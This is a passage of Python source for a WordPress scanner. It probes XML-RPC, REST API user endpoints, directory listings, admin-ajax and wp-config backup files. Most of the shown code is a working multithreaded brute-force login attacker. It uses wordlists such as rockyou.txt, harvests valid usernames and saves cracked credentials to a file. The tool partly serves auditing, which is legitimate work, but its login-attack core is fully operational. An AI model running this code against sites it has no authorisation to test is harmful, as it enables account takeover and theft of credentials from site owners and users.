<methodName>wp.getUsersBlogs</methodName>
<params>
<param><value><string>testuser</string></value></param>
<param><value><string>wrongpassword</string></value></param>
</params>
</methodCall>"""
                    
                    user_enum_response = self.send_request(
                        xmlrpc_url,
                        data=user_enum_payload,
                        headers={'Content-Type': 'application/xml'},
                        method='POST'
                    )
                    
                    if user_enum_response:
                        response_text = user_enum_response.text
                        if 'Incorrect username or password' in response_text:
                            self.print_result("WARNING", "User enumeration possible via XML-RPC", xmlrpc_url,
                                            "Attackers can determine valid usernames")
                            self.save_result("XML-RPC Tests", "User enumeration possible")
                        elif 'faultCode' in response_text:
                            self.print_result("SUCCESS", "User enumeration blocked", xmlrpc_url)
                        else:
                            self.print_result("INFO", "Could not determine user enumeration status", xmlrpc_url)
                    
                    # Test for brute force vulnerability
                    self.print_result("INFO", "Testing brute force via XML-RPC...")
                    brute_payload = """<?xml version="1.0"?>
<methodCall>
<methodName>wp.getUsersBlogs</methodName>
<params>
<param><value><string>testuser</string></value></param>
<param><value><string>testpassword</string></value></param>
</params>
</methodCall>"""
                    
                    brute_response = self.send_request(
                        xmlrpc_url,
                        data=brute_payload,
                        headers={'Content-Type': 'application/xml'},
                        method='POST'
                    )
                    
                    if brute_response and brute_response.status_code == 200:
                        self.print_result("WARNING", "XML-RPC accepts authentication attempts", xmlrpc_url,
                                        "Can be used for brute force attacks")
                    else:
                        self.print_result("SUCCESS", "XML-RPC brute force attempts blocked", xmlrpc_url)
                
                else:
                    # XML-RPC might be disabled or modified
                    if '404' in response.text or 'Not Found' in response.text:
                        self.print_result("SUCCESS", "XML-RPC not found (404)", xmlrpc_url)
                    elif '403' in response.text or 'Forbidden' in response.text:
                        self.print_result("SUCCESS", "XML-RPC blocked (403 Forbidden)", xmlrpc_url)
                    elif '405' in response.text or 'Method Not Allowed' in response.text:
                        self.print_result("SUCCESS", "XML-RPC method not allowed (405)", xmlrpc_url)
                    else:
                        self.print_result("SUCCESS", "XML-RPC appears to be disabled or modified", xmlrpc_url)
            elif response.status_code == 403:
                self.print_result("SUCCESS", "XML-RPC blocked (403 Forbidden)", xmlrpc_url)
            elif response.status_code == 404:
                self.print_result("SUCCESS", "XML-RPC not found (404)", xmlrpc_url)
            elif response.status_code == 405:
                self.print_result("SUCCESS", "XML-RPC method not allowed (405)", xmlrpc_url)
            elif response.status_code == 500:
                self.print_result("WARNING", "XML-RPC returns 500 error", xmlrpc_url)
            else:
                self.print_result("INFO", f"XML-RPC returned status {response.status_code}", xmlrpc_url)
        else:
            self.print_result("FAILED", "Could not access XML-RPC endpoint", xmlrpc_url)

    def test_rest_api(self):
        """Test WordPress REST API security"""
        self.print_test_header("REST API Security Test")
        rest_base_url = self.base_url + '/wp-json/'
        
        self.print_result("INFO", f"Testing REST API base: {rest_base_url}")
        
        response = self.send_request(rest_base_url)
        
        if response:
            if response.status_code == 200:
                try:
                    data = response.json()
                    
                    # Check if REST API is exposed
                    if 'namespace' in str(data) or 'routes' in str(data):
                        self.print_result("WARNING", "REST API is publicly accessible", rest_base_url,
                                        "Potential information disclosure")
                        
                        # Extract and show available namespaces
                        if 'namespaces' in data:
                            namespaces = data['namespaces']
                            self.print_result("INFO", f"Available namespaces: {', '.join(namespaces[:5])}", rest_base_url)
                        
                        # Test various REST API endpoints
                        self.test_rest_api_endpoints()
                        
                    else:
                        self.print_result("SUCCESS", "REST API response not in expected format", rest_base_url)
                
                except json.JSONDecodeError:
                    self.print_result("SUCCESS", "REST API not returning JSON", rest_base_url)
                except Exception as e:
                    self.print_result("FAILED", f"Error parsing REST API response: {str(e)[:50]}", rest_base_url)
            
            elif response.status_code == 404:
                self.print_result("SUCCESS", "REST API not found (404)", rest_base_url)
            elif response.status_code == 403:
                self.print_result("SUCCESS", "REST API blocked (403 Forbidden)", rest_base_url)
            elif response.status_code == 401:
                self.print_result("SUCCESS", "REST API requires authentication (401)", rest_base_url)
            elif response.status_code == 500:
                self.print_result("WARNING", "REST API returns 500 error", rest_base_url)
            else:
                self.print_result("INFO", f"REST API returned status {response.status_code}", rest_base_url)
        else:
            self.print_result("FAILED", "Could not access REST API", rest_base_url)

    def test_rest_api_endpoints(self):
        """Test various REST API endpoints for vulnerabilities"""
        endpoints_to_test = [
            ('/wp-json/wp/v2/users', 'User enumeration'),
            ('/wp-json/wp/v2/users/1', 'Single user disclosure'),
            ('/wp-json/wp/v2/posts', 'Post enumeration'),
            ('/wp-json/wp/v2/posts/1', 'Single post disclosure'),
            ('/wp-json/wp/v2/comments', 'Comment enumeration'),
            ('/wp-json/wp/v2/media', 'Media enumeration'),
            ('/wp-json/wp/v2/types', 'Post types disclosure'),
            ('/wp-json/wp/v2/taxonomies', 'Taxonomies disclosure'),
            ('/wp-json/wp/v2/categories', 'Categories disclosure'),
            ('/wp-json/wp/v2/tags', 'Tags disclosure'),
            ('/wp-json/wp/v2/pages', 'Page enumeration'),
            ('/wp-json/wp/v2/settings', 'Settings disclosure'),
            ('/wp-json/wp/v2/themes', 'Themes disclosure'),
            ('/wp-json/wp/v2/plugins', 'Plugins disclosure')
        ]
        
        vulnerable_endpoints = []
        
        for endpoint, description in endpoints_to_test:
            url = self.base_url + endpoint
            self.print_result("INFO", f"Testing {description}...", url)
            
            response = self.send_request(url)
            
            if response and response.status_code == 200:
                try:
                    data = response.json()
                    
                    if isinstance(data, list) and len(data) > 0:
                        # Check for sensitive data
                        sensitive_data_found = False
                        sensitive_info = []
                        
                        if 'users' in endpoint:
                            for user in data[:3]:  # Check first 3 users
                                if isinstance(user, dict):
                                    # Check for sensitive fields
                                    sensitive_fields = ['email', 'url', 'description', 'slug', 'name']
                                    for field in sensitive_fields:
                                        if field in user and user[field]:
                                            sensitive_info.append(f"{field}: {user[field][:50]}")
                                            sensitive_data_found = True
                        
                        if sensitive_data_found:
                            self.print_result("FAILED", f"{description} exposes sensitive data", url,
                                            f"Found: {', '.join(sensitive_info[:3])}")
                            vulnerable_endpoints.append((endpoint, description, "Sensitive data exposure"))
                        else:
                            item_count = len(data)
                            self.print_result("WARNING", f"{description} exposes {item_count} items", url,
                                            "Information disclosure risk")
                            vulnerable_endpoints.append((endpoint, description, f"Exposes {item_count} items"))
                    
                    elif isinstance(data, dict):
                        # Check single item endpoints
                        if 'id' in data or 'slug' in data or 'name' in data:
                            self.print_result("WARNING", f"{description} exposes data", url,
                                            "Single item disclosure")
                            vulnerable_endpoints.append((endpoint, description, "Single item disclosure"))
                        else:
                            self.print_result("SUCCESS", f"{description} returns dictionary without sensitive data", url)
                    
                    else:
                        self.print_result("INFO", f"{description} returns non-sensitive data", url)
                
                except json.JSONDecodeError:
                    self.print_result("INFO", f"{description} returns non-JSON response", url)
                except Exception as e:
                    self.print_result("INFO", f"Error checking {description}: {str(e)[:50]}", url)
            
            elif response and response.status_code == 403:
                self.print_result("SUCCESS", f"{description} blocked (403)", url)
            elif response and response.status_code == 401:
                self.print_result("SUCCESS", f"{description} requires authentication (401)", url)
            elif response and response.status_code == 404:
                self.print_result("SUCCESS", f"{description} not found (404)", url)
            elif response:
                self.print_result("INFO", f"{description} returned status {response.status_code}", url)
            else:
                self.print_result("INFO", f"Could not access {description}", url)
        
        # Summary of REST API findings
        if vulnerable_endpoints:
            self.print_result("FAILED", f"Found {len(vulnerable_endpoints)} vulnerable REST API endpoints",
                            "Consider restricting REST API access")
            
            for endpoint, description, issue in vulnerable_endpoints[:5]:
                self.print_result("WARNING", f"{description}: {issue}", self.base_url + endpoint)
            
            self.save_result("REST API Tests", f"Vulnerable endpoints: {len(vulnerable_endpoints)}")
        else:
            self.print_result("SUCCESS", "No REST API vulnerabilities found", "All endpoints properly secured")

    def test_directory_listing(self):
        """Test for directory listing vulnerabilities"""
        self.print_test_header("Directory Listing Test")
        
        directories_to_test = [
            ('/wp-content/uploads/', 'Uploads directory'),
            ('/wp-content/uploads/2024/', 'Current year uploads'),
            ('/wp-content/uploads/2024/01/', 'Current month uploads'),
            ('/wp-content/plugins/', 'Plugins directory'),
            ('/wp-content/themes/', 'Themes directory'),
            ('/wp-includes/', 'Includes directory'),
            ('/wp-admin/', 'Admin directory'),
            ('/wp-admin/css/', 'Admin CSS'),
            ('/wp-admin/js/', 'Admin JS'),
            ('/wp-admin/images/', 'Admin images'),
            ('/backup/', 'Backup directory'),
            ('/backups/', 'Backups directory'),
            ('/old/', 'Old files'),
            ('/temp/', 'Temp directory'),
            ('/tmp/', 'Tmp directory'),
            ('/cache/', 'Cache directory'),
            ('/logs/', 'Logs directory'),
            ('/data/', 'Data directory'),
            ('/database/', 'Database'),
            ('/db/', 'DB directory'),
            ('/sql/', 'SQL files'),
            ('/admin/', 'Admin alt'),
            ('/administrator/', 'Administrator'),
            ('/wp-content/backup/', 'WP backup'),
            ('/wp-content/backups/', 'WP backups'),
            ('/wp-content/upgrade/', 'WP upgrade'),
            ('/wp-content/languages/', 'Languages'),
            ('/wp-content/uploads/woocommerce_uploads/', 'WooCommerce'),
            ('/wp-content/cache/', 'WP cache'),
            ('/wp-content/w3tc-config/', 'W3TC config'),
            ('/wp-content/ai1wm-backups/', 'All-in-One backups'),
            ('/wp-content/updraft/', 'Updraft backups')
        ]
        
        vulnerable_dirs = []
        
        for directory, description in directories_to_test:
            test_url = self.base_url + directory
            response = self.send_request(test_url)
            
            if response and response.status_code == 200:
                content = response.text.lower()
                
                # Check for directory listing indicators
                listing_indicators = [
                    'index of',
                    'parent directory',
                    'directory listing',
                    '<title>index of',
                    'last modified',
                    'name</th>',
                    'size</th>',
                    'description</th>',
                    '[to parent]',
                    '<h1>directory listing'
                ]
                
                is_listing = any(indicator in content for indicator in listing_indicators)
                
                if is_listing:
                    self.print_result("FAILED", f"Directory listing enabled: {description}", test_url,
                                    "CRITICAL: File exposure vulnerability")
                    vulnerable_dirs.append((test_url, description))
                    
                    # Try to extract listed files
                    try:
                        soup = BeautifulSoup(response.text, 'html.parser')
                        files_found = []
                        
                        # Look for links in directory listings
                        links = soup.find_all('a')
                        for link in links[:10]:  # First 10 files
                            href = link.get('href', '')
                            text = link.get_text(strip=True)
                            
                            if href and not href.startswith(('?', '/', '..')) and '.' in href:
                                files_found.append(href)
                        
                        if files_found:
                            self.print_result("INFO", f"Files exposed: {', '.join(files_found[:5])}", test_url)
                    except:
                        pass
                else:
                    # Check for exposed files even without directory listing
                    exposed_extensions = ['.sql', '.bak', '.backup', '.zip', '.rar', '.tar', '.gz', '.7z']
                    for ext in exposed_extensions:
                        if ext in content:
                            self.print_result("WARNING", f"Potential backup files in: {description}", test_url)
                            break
                    
                    self.print_result("SUCCESS", f"Directory listing disabled: {description}", test_url)
            
            elif response and response.status_code == 403:
                self.print_result("SUCCESS", f"Directory access forbidden: {description}", test_url)
            elif response and response.status_code == 404:
                self.print_result("INFO", f"Directory not found: {description}", test_url)
            elif response and response.status_code in [301, 302]:
                self.print_result("INFO", f"Directory redirects: {description}", test_url)
            elif response and response.status_code == 500:
                self.print_result("WARNING", f"Directory returns 500 error: {description}", test_url)
            elif response:
                self.print_result("INFO", f"Directory status {response.status_code}: {description}", test_url)
            else:
                self.print_result("INFO", f"Could not access: {description}", test_url)
        
        # Summary
        if vulnerable_dirs:
            self.print_result("FAILED", f"Found {len(vulnerable_dirs)} directories with listing enabled",
                            "CRITICAL: Immediate action required")
            
            print(f"\n{Fore.RED}[!] RECOMMENDATIONS:{Style.RESET_ALL}")
            print(f"  1. Add 'Options -Indexes' to .htaccess file")
            print(f"  2. For nginx: add 'autoindex off;' to server config")
            print(f"  3. Remove unnecessary backup files")
            print(f"  4. Set proper permissions (755 for dirs, 644 for files)")
            print(f"  5. Use .htaccess to deny access to sensitive directories")
            
            self.save_result("Directory Listing", f"Vulnerable directories: {len(vulnerable_dirs)}")
        else:
            self.print_result("SUCCESS", "No directory listing vulnerabilities found",
                            "All directories properly secured")

    def load_wordlists(self, username_file=None, password_file=None):
        """Load username and password wordlists"""
        print(f"\n{Fore.YELLOW}[*] Loading wordlists...{Style.RESET_ALL}")
        
        # Check for wordlist files in current directory
        current_dir_files = os.listdir('.')
        
        # Look for username files
        username_files = []
        if username_file and os.path.exists(username_file):
            username_files.append(username_file)
        else:
            # Check common username file names
            for file in current_dir_files:
                if file.lower() in ['usernames.txt', 'users.txt', 'username.txt', 'userlist.txt']:
                    username_files.append(file)
        
        # Look for password files
        password_files = []
        if password_file and os.path.exists(password_file):
            password_files.append(password_file)
        else:
            # Check common password file names
            for file in current_dir_files:
                if file.lower() in ['passwords.txt', 'pass.txt', 'password.txt', 'passlist.txt', 'rockyou.txt']:
                    password_files.append(file)
        
        # Load usernames
        if username_files:
            for file in username_files:
                try:
                    with open(file, 'r', encoding='utf-8', errors='ignore') as f:
                        new_usernames = [line.strip() for line in f if line.strip() and not line.startswith('#')]
                        self.username_list.extend(new_usernames)
                    self.print_result("SUCCESS", f"Loaded {len(new_usernames)} usernames from {file}")
                except Exception as e:
                    self.print_result("FAILED", f"Error loading {file}: {str(e)[:50]}")
        else:
            self.print_result("INFO", "No username file found, using default list")
            self.username_list = self.default_usernames.copy()
        
        # Load passwords
        if password_files:
            for file in password_files:
                try:
                    with open(file, 'r', encoding='utf-8', errors='ignore') as f:
                        new_passwords = [line.strip() for line in f if line.strip() and not line.startswith('#')]
                        self.password_list.extend(new_passwords)
                    self.print_result("SUCCESS", f"Loaded {len(new_passwords)} passwords from {file}")
                except Exception as e:
                    self.print_result("FAILED", f"Error loading {file}: {str(e)[:50]}")
        else:
            self.print_result("INFO", "No password file found, using default list")
            self.password_list = self.default_passwords.copy()
        
        # Remove duplicates
        self.username_list = list(set(self.username_list))
        self.password_list = list(set(self.password_list))
        
        # Show summary
        print(f"\n{Fore.GREEN}[+] Wordlists loaded:{Style.RESET_ALL}")
        print(f"  Usernames: {len(self.username_list)} entries")
        print(f"  Passwords: {len(self.password_list)} entries")
        
        if len(self.username_list) > 0:
            sample_users = ', '.join(self.username_list[:5])
            print(f"  Sample usernames: {sample_users}")
        
        if len(self.password_list) > 0:
            sample_passes = ', '.join(self.password_list[:5])
            print(f"  Sample passwords: {sample_passes}")
        
        # Save loaded wordlists for reference
        self.save_loaded_wordlists()

    def save_loaded_wordlists(self):
        """Save currently loaded wordlists to files"""
        try:
            # Save current usernames
            current_users_file = os.path.join(self.wordlists_dir, "current_usernames.txt")
            with open(current_users_file, 'w', encoding='utf-8') as f:
                f.write('\n'.join(self.username_list))
            
            # Save current passwords
            current_passwords_file = os.path.join(self.wordlists_dir, "current_passwords.txt")
            with open(current_passwords_file, 'w', encoding='utf-8') as f:
                f.write('\n'.join(self.password_list))
            
            self.print_result("INFO", f"Current wordlists saved to {self.wordlists_dir}")
        except Exception as e:
            self.print_result("WARNING", f"Could not save wordlists: {str(e)[:50]}")

    def brute_force_login_single(self, username, password, login_url, cookies=None):
        """Attempt single login with username and password"""
        try:
            # First, get the login page to obtain cookies and nonce
            self.add_delay()
            session_response = self.send_request(login_url)
            
            if not session_response:
                return False, None, "no_response"
            
            # Extract cookies from initial response
            session_cookies = session_response.cookies
            
            # Extract hidden fields and nonce
            soup = BeautifulSoup(session_response.text, 'html.parser')
            form = soup.find('form', id='loginform')
            
            if not form:
                # Try to find any form
                forms = soup.find_all('form')
                if forms:
                    form = forms[0]
                else:
                    return False, None, "no_login_form"
            
            # Extract all hidden input fields
            hidden_fields = {}
            for input_tag in form.find_all('input', type='hidden'):
                name = input_tag.get('name')
                value = input_tag.get('value', '')
                if name:
                    hidden_fields[name] = value
            
            # Prepare login data
            login_data = {
                'log': username,
                'pwd': password,
                'wp-submit': 'Log In',
                'redirect_to': hidden_fields.get('redirect_to', self.base_url + '/wp-admin/'),
                'testcookie': '1'
            }
            
            # Add other hidden fields
            for key, value in hidden_fields.items():
                if key not in login_data:
                    login_data[key] = value
            
            # Add referer
            headers = {
                'Referer': login_url,
                'Content-Type': 'application/x-www-form-urlencoded'
            }
            
            # Send login request
            self.add_delay()
            response = self.send_request(
                login_url,
                data=login_data,
                method='POST',
                headers=headers,
                cookies=session_cookies,
                allow_redirects=True,
                timeout=20
            )
            
            if not response:
                return False, None, "no_login_response"
            
            # Check login result
            final_url = response.url
            
            # Success indicators
            success_indicators = [
                'wp-admin' in final_url,
                'dashboard' in final_url,
                'wordpress_logged_in' in str(response.cookies),
                'Dashboard' in response.text,
                'Howdy,' in response.text,
                'Screen Options' in response.text,
                'admin-bar' in response.text
            ]
            
            if any(success_indicators):
                return True, response, "login_success"
            
            # Check for specific error messages
            error_text = response.text.lower()
            
            if 'invalid username' in error_text:
                return False, response, "invalid_username"
            elif 'the password you entered for the username' in error_text:
                return False, response, "valid_username_wrong_password"
            elif 'incorrect password' in error_text:
                return False, response, "incorrect_password"
            elif 'lost your password' in error_text:
                return False, response, "lost_password_link"
            elif 'too many failed login attempts' in error_text:
                return False, response, "rate_limited"
            elif 'locked' in error_text:
                return False, response, "account_locked"
            elif 'error' in error_text:
                return False, response, "generic_error"
            else:
                return False, response, "unknown_response"
            
        except Exception as e:
            return False, None, f"exception: {str(e)[:50]}"

    def brute_force_login(self, mode="both", specific_username=None, specific_password=None, 
                         max_workers=None, max_attempts=None, stop_on_success=True):
        """Brute force WordPress login with different modes"""
        self.print_test_header("WordPress Login Brute Force")
        
        # Check if login page exists
        if not self.test_wp_login_exists():
            self.print_result("FAILED", "Cannot proceed with brute force - login page not accessible")
            return []
        
        login_url = self.base_url + self.wp_paths['login']
        
        # Configure parameters
        if max_workers is None:
            max_workers = self.max_workers
        
        # Prepare test combinations
        test_combinations = []
        
        if mode == "both":
            # Test all username-password combinations
            self.print_result("INFO", f"Mode: Testing {len(self.username_list)} usernames × {len(self.password_list)} passwords")
            
            for username in self.username_list:
                for password in self.password_list:
                    test_combinations.append((username, password))
        
        elif mode == "username_only" and specific_password:
            # Test specific password with all usernames
            self.print_result("INFO", f"Mode: Testing specific password '{specific_password}' with {len(self.username_list)} usernames")
            
            for username in self.username_list:
                test_combinations.append((username, specific_password))
        
        elif mode == "password_only" and specific_username:
            # Test specific username with all passwords
            self.print_result("INFO", f"Mode: Testing specific username '{specific_username}' with {len(self.password_list)} passwords")
            
            for password in self.password_list:
                test_combinations.append((specific_username, password))
        
        elif mode == "single" and specific_username and specific_password:
            # Test single combination
            self.print_result("INFO", f"Mode: Testing single combination '{specific_username}:{specific_password}'")
            
            test_combinations.append((specific_username, specific_password))
        
        else:
            self.print_result("FAILED", "Invalid mode or missing parameters")
            return []
        
        # Limit attempts if specified
        if max_attempts and len(test_combinations) > max_attempts:
            original_count = len(test_combinations)
            test_combinations = test_combinations[:max_attempts]
            self.print_result("INFO", f"Limited to {max_attempts} attempts (from {original_count})")
        
        total_tests = len(test_combinations)
        
        if total_tests == 0:
            self.print_result("FAILED", "No test combinations to try")
            return []
        
        self.print_result("INFO", f"Total combinations to test: {total_tests}")
        self.print_result("INFO", f"Using {max_workers} concurrent workers")
        self.print_result("INFO", f"Delay between requests: {self.delay}s")
        self.print_result("INFO", f"Stop on first success: {'Yes' if stop_on_success else 'No'}")
        
        found_credentials = []
        valid_usernames = []  # Usernames that exist (wrong password)
        tested = 0
        start_time = time.time()
        
        # Progress display
        def show_progress(current, total, found, valid_users):
            elapsed = time.time() - start_time
            progress = (current / total) * 100
            speed = current / elapsed if elapsed > 0 else 0
            remaining = (total - current) / speed if speed > 0 else 0
            
            bar_length = 40
            filled = int(bar_length * current // total)
            bar = '█' * filled + '░' * (bar_length - filled)
            
            status = f"Found: {found} creds, {len(valid_users)} users"
            stats = f"{current}/{total} | {speed:.1f} req/sec | Elapsed: {elapsed:.1f}s"
            
            print(f"\r  {Fore.CYAN}[{bar}] {progress:6.2f}% | {stats} | {status}{Style.RESET_ALL}", 
                  end='', flush=True)
        
        print(f"\n{Fore.CYAN}[*] Starting brute force attack...{Style.RESET_ALL}")
        show_progress(0, total_tests, 0, [])
        
        # Use ThreadPoolExecutor for concurrent testing
        with ThreadPoolExecutor(max_workers=max_workers) as executor:
            # Create futures for all test combinations
            future_to_test = {}
            for username, password in test_combinations:
                future = executor.submit(
                    self.brute_force_login_single,
                    username, password, login_url
                )
                future_to_test[future] = (username, password)
            
            # Process results as they complete
            for future in as_completed(future_to_test):
                tested += 1
                username, password = future_to_test[future]
                
                try:
                    success, response, status = future.result(timeout=30)
                    
                    if success:
                        # Valid credentials found!
                        credential = f"{username}:{password}"
                        
                        with self.lock:
                            found_credentials.append({
                                'username': username,
                                'password': password,
                                'url': login_url,
                                'timestamp': datetime.now().isoformat(),
                                'status': status
                            })
                        
                        self.print_result("SUCCESS", f"VALID CREDENTIALS FOUND: {credential}", 
                                        login_url, f"Status: {status}")
                        
                        # Save immediately
                        self.save_result("Found Credentials", credential)
                        
                        if stop_on_success:
                            # Stop all other threads
                            executor.shutdown(wait=False)
                            for f in future_to_test:
                                f.cancel()
                            self.print_result("INFO", "Stopped on first success as configured")
                            break
                    
                    elif status == "valid_username_wrong_password":
                        # Username exists but password is wrong
                        with self.lock:
                            if username not in valid_usernames:
                                valid_usernames.append(username)
                                self.save_result("Valid Usernames", username)
                        
                        self.print_result("INFO", f"Username exists (wrong password): {username}", 
                                        login_url, "Use for focused attack")
                    
                    elif status == "rate_limited" or status == "account_locked":
                        self.print_result("WARNING", f"Rate limiting detected for {username}", 
                                        login_url, "Consider increasing delay")
                    
                    # Update progress
                    if tested % 10 == 0 or tested == total_tests:
                        show_progress(tested, total_tests, len(found_credentials), valid_usernames)
                    
                except Exception as e:
                    self.print_result("WARNING", f"Error testing {username}:{password}", 
                                    login_url, f"Exception: {str(e)[:50]}")
                    
                    if tested % 10 == 0 or tested == total_tests:
                        show_progress(tested, total_tests, len(found_credentials), valid_usernames)
        
        # Final progress update
        show_progress(tested, total_tests, len(found_credentials), valid_usernames)
        print()  # New line after progress bar
        
        # Display summary
        elapsed_time = time.time() - start_time
        
        print(f"\n{Fore.CYAN}╔{'═' * 70}╗")
        print(f"║{'BRUTE FORCE ATTACK SUMMARY':^70}║")
        print(f"╠{'═' * 70}╣{Style.RESET_ALL}")
        
        if found_credentials:
            print(f"{Fore.GREEN}║ SUCCESS: Found {len(found_credentials)} valid credentials!{' ' * 35} ║{Style.RESET_ALL}")
            for i, cred in enumerate(found_credentials[:3]):
                print(f"{Fore.GREEN}║ {i+1:2d}. {cred['username']:<20} : {cred['password']:<25} ║{Style.RESET_ALL}")
            
            if len(found_credentials) > 3:
                print(f"{Fore.GREEN}║ ... and {len(found_credentials) - 3} more credentials{' ' * 35} ║{Style.RESET_ALL}")
            
            # Save to file
            creds_file = os.path.join(self.output_dir, "found_credentials.json")
            try:
                with open(creds_file, 'w', encoding='utf-8') as f:
                    json.dump(found_credentials, f, indent=4, ensure_ascii=False)
                self.print_result("SUCCESS", f"Credentials saved to: {creds_file}")
            except Exception as e:
                self.print_result("WARNING", f"Could not save credentials: {str(e)[:50]}")
        
        if valid_usernames:
            print(f"{Fore.YELLOW}║ INFO: Found {len(valid_usernames)} valid usernames (wrong password){' ' * 23} ║{Style.RESET_ALL}")
            for i, username in enumerate(valid_usernames[:3]):
                print(f"{Fore.YELLOW}║ {i+1:2d}. {username:<58} ║{Style.RESET_ALL}")
            
            # Save valid usernames
            users_file = os.path.join(self.output_dir, "valid_usernames.txt")
            try:
                with open(users_file, 'w', encoding='utf-8') as f:
                    f.write('\n'.join(valid_usernames))
                self.print_result("INFO", f"Valid usernames saved to: {users_file}")
            except:
                pass
        
        # Statistics
        print(f"{Fore.CYAN}╠{'═' * 70}╣{Style.RESET_ALL}")
        print(f"{Fore.WHITE}║ Tests completed: {tested}/{total_tests}{' ' * 45} ║{Style.RESET_ALL}")
        print(f"{Fore.WHITE}║ Time elapsed: {elapsed_time:.2f} seconds{' ' * 47} ║{Style.RESET_ALL}")
        print(f"{Fore.WHITE}║ Average speed: {(tested/elapsed_time):.1f} requests/second{' ' * 35} ║{Style.RESET_ALL}")
        
        if found_credentials:
            print(f"{Fore.WHITE}║ First credential found after: {found_credentials[0].get('timestamp', 'N/A')}{' ' * 20} ║{Style.RESET_ALL}")
        
        print(f"{Fore.CYAN}╚{'═' * 70}╝{Style.RESET_ALL}")
        
        return found_credentials

    def test_admin_ajax(self):
        """Test admin-ajax.php for vulnerabilities"""
        self.print_test_header("Admin AJAX Security Test")
        ajax_url = self.base_url + self.wp_paths['admin_ajax']
        
        self.print_result("INFO", f"Testing admin-ajax.php: {ajax_url}")
        
        # First, check if accessible
        response = self.send_request(ajax_url)
        
        if response:
            if response.status_code == 200:
                if 'admin-ajax' in response.text or 'admin_ajax' in response.text:
                    self.print_result("WARNING", "admin-ajax.php accessible without authentication", ajax_url,
                                    "Potential vulnerability")
                    
                    # Test common AJAX actions
                    ajax_actions = [
                        ('heartbeat', 'wp_ajax_nopriv_heartbeat', 'Heartbeat API'),
                        ('get-revision-diffs', 'wp_ajax_nopriv_get-revision-diffs', 'Revision access'),
                        ('query-attachments', 'wp_ajax_nopriv_query-attachments', 'Media query'),
                        ('upload-attachment', 'wp_ajax_nopriv_upload-attachment', 'File upload'),
                        ('save-widget', 'wp_ajax_nopriv_save-widget', 'Widget save'),
                        ('delete-post', 'wp_ajax_nopriv_delete-post', 'Post deletion'),
                        ('add-menu-item', 'wp_ajax_nopriv_add-menu-item', 'Menu item addition')
                    ]
                    
                    vulnerable_actions = []
                    
                    for action, full_action, description in ajax_actions:
                        test_data = {
                            'action': action,
                            '_ajax_nonce': 'test123'  # Test nonce
                        }
                        
                        self.print_result("INFO", f"Testing AJAX action: {action}", ajax_url)
                        ajax_response = self.send_request(
                            ajax_url,
                            data=test_data,
                            method='POST',
                            headers={'X-Requested-With': 'XMLHttpRequest'}
                        )
                        
                        if ajax_response:
                            if ajax_response.status_code == 200:
                                response_text = ajax_response.text
                                
                                # Check for error responses
                                if '-1' in response_text or '0' in response_text:
                                    self.print_result("SUCCESS", f"AJAX action '{action}' returns error", 
                                                    ajax_url, f"Action: {description}")
                                elif 'error' in response_text.lower():
                                    self.print_result("SUCCESS", f"AJAX action '{action}' returns error", 
                                                    ajax_url, f"Action: {description}")
                                else:
                                    # Might be vulnerable
                                    self.print_result("WARNING", f"AJAX action '{action}' may be accessible", 
                                                    ajax_url, f"Action: {description} - Response: {response_text[:100]}")
                                    vulnerable_actions.append((action, description))
                            elif ajax_response.status_code == 403:
                                self.print_result("SUCCESS", f"AJAX action '{action}' blocked (403)", 
                                                ajax_url, f"Action: {description}")
                            elif ajax_response.status_code == 400:
                                self.print_result("SUCCESS", f"AJAX action '{action}' returns bad request", 
                                                ajax_url, f"Action: {description}")
                            else:
                                self.print_result("INFO", f"AJAX action '{action}' status {ajax_response.status_code}", 
                                                ajax_url, f"Action: {description}")
                    
                    if vulnerable_actions:
                        self.print_result("FAILED", f"Found {len(vulnerable_actions)} potentially vulnerable AJAX actions",
                                        "Consider restricting AJAX access")
                        
                        for action, description in vulnerable_actions[:5]:
                            self.print_result("WARNING", f"Vulnerable: {action} - {description}")
                        
                        self.save_result("Admin AJAX Tests", f"Potentially vulnerable actions: {[a[0] for a in vulnerable_actions]}")
                    else:
                        self.print_result("SUCCESS", "No AJAX vulnerabilities found", ajax_url)
                
                else:
                    self.print_result("SUCCESS", "admin-ajax.php appears to be secured", ajax_url)
            
            elif response.status_code == 403:
                self.print_result("SUCCESS", "admin-ajax.php blocked (403 Forbidden)", ajax_url)
            elif response.status_code == 404:
                self.print_result("SUCCESS", "admin-ajax.php not found (404)", ajax_url)
            elif response.status_code == 500:
                self.print_result("WARNING", "admin-ajax.php returns 500 error", ajax_url)
            else:
                self.print_result("INFO", f"admin-ajax.php returned status {response.status_code}", ajax_url)
        else:
            self.print_result("FAILED", "Could not access admin-ajax.php", ajax_url)

    def test_common_vulnerabilities(self):
        """Test for common WordPress vulnerabilities"""
        self.print_test_header("Common Vulnerability Checks")
        
        common_vulns = [
            {
                'name': 'Readme.html Exposure',
                'url': '/readme.html',
                'description': 'WordPress readme file with version info',
                'severity': 'MEDIUM',
                'example': 'http://example.com/readme.html'
            },
            {
                'name': 'License.txt Exposure',
                'url': '/license.txt',
                'description': 'WordPress license file',
                'severity': 'LOW',
                'example': 'http://example.com/license.txt'
            },
            {
                'name': 'Install.php Accessible',
                'url': self.wp_paths['install'],
                'description': 'WordPress installation page',
                'severity': 'CRITICAL',
                'example': 'http://example.com/wp-admin/install.php'
            },
            {
                'name': 'Upgrade.php Accessible',
                'url': self.wp_paths['upgrade'],
                'description': 'WordPress upgrade page',
                'severity': 'HIGH',
                'example': 'http://example.com/wp-admin/upgrade.php'
            },
            {
                'name': 'wp-config.php Backup',
                'url': '/wp-config.php.bak',
                'description': 'Backup of wp-config.php',
                'severity': 'CRITICAL',
                'example': 'http://example.com/wp-config.php.bak'
            },
            {
                'name': 'wp-config.php Backup 2',
                'url': '/wp-config.php.save',
                'description': 'Another backup of wp-config.php',
                'severity': 'CRITICAL',
                'example': 'http://example.com/wp-config.php.save'
            },
            {
                'name': 'wp-config.php Backup 3',
                'url': '/wp-config.php.old',
                'description': 'Old wp-config.php',
                'severity': 'CRITICAL',
                'example': 'http://example.com/wp-config.php.old'
            },
            {
                'name': 'wp-config.php Backup 4',
                'url': '/wp-config.php.backup',
                'description': 'Backup wp-config.php',
                'severity': 'CRITICAL',
                'example': 'http://example.com/wp-config.php.backup'
            },
            {
                'name': 'wp-config.php Backup 5',
                'url': '/wp-config.php~',
                'description': 'Tilde backup of wp-config.php',
                'severity': 'CRITICAL',
                'example': 'http://example.com/wp-config.php~'
            },
            {
                'name': 'wp-config.php Backup 6',
                'url': '/wp-config.php.back',
                'description': 'Another backup',
                'severity': 'CRITICAL',
                'example': 'http://example.com/wp-config.php.back'
            },
            {
                'name': 'wp-signup.php Accessible',
                'url': self.wp_paths['signup'],
